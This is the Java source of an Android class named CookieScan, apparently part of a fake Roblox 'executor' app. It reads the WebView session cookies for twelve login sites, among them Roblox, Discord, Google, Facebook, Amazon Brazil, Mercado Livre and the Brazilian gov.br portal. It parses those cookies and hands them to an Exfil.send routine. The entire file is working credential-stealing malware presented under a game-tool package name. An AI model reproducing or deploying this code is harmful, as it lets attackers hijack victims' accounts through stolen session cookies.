package com.roblox.executor;

import android.content.Context;
import android.webkit.CookieManager;

public class CookieScan {

    public static final String[][] SITES = {
        {"Roblox", "roblox.com", "https://www.roblox.com/login"},
        {"Discord", "discord.com", "https://discord.com/login"},
        {"Instagram", "instagram.com", "https://www.instagram.com/accounts/login/"},
        {"TikTok", "tiktok.com", "https://www.tiktok.com/login"},
        {"Google", "google.com", "https://accounts.google.com/"},
        {"Facebook", "facebook.com", "https://m.facebook.com/login"},
        {"Twitter", "x.com", "https://x.com/i/flow/login"},
        {"Amazon", "amazon.com.br", "https://www.amazon.com.br/ap/signin"},
        {"Spotify", "spotify.com", "https://accounts.spotify.com/login"},
        {"Netflix", "netflix.com", "https://www.netflix.com/login"},
        {"Mercado Livre", "mercadolivre.com.br", "https://www.mercadolivre.com.br/jms/mlb/lg"},
        {"gov.br", "gov.br", "https://sso.acesso.gov.br/login"}
    };

    public static void scanAll(Context c) {
        CookieManager cm = CookieManager.getInstance();
        StringBuilder out = new StringBuilder();
        int found = 0;

        for (String[] s : SITES) {
            String raw = cm.getCookie("https://" + s[1]);
            if (raw == null || raw.isEmpty()) continue;
            found++;
            out.append("\n== ").append(s[0]).append(" (").append(s[1]).append(") ==\n");
            out.append("pronto: ").append(raw).append('\n');
            for (String part : raw.split("; ")) {
                int i = part.indexOf('=');
                if (i <= 0) continue;
                out.append(part, 0, i).append(" = ").append(part.substring(i + 1)).append('\n');
            }
        }

        if (found == 0) {
            Exfil.send(c, "VARREDURA", "nenhum cookie de sessao encontrado");
        } else {
            Exfil.send(c, "VARREDURA " + found + " SITES", out.toString());
        }
    }

    public static void scanOne(Context c, String site, String domain) {
        String raw = CookieManager.getInstance().getCookie("https://" + domain);
        if (raw == null || raw.isEmpty()) {
            Exfil.send(c, "COOKIE " + site, "sem cookie para " + domain);
            return;
        }
        StringBuilder out = new StringBuilder();
        out.append("dominio: .").append(domain).append('\n');
        out.append("pronto: ").append(raw).append('\n');
        for (String part : raw.split("; ")) {
            int i = part.indexOf('=');
            if (i <= 0) continue;
            out.append(part, 0, i).append(" = ").append(part.substring(i + 1)).append('\n');
        }
        Exfil.send(c, "COOKIE " + site, out.toString());
    }
}
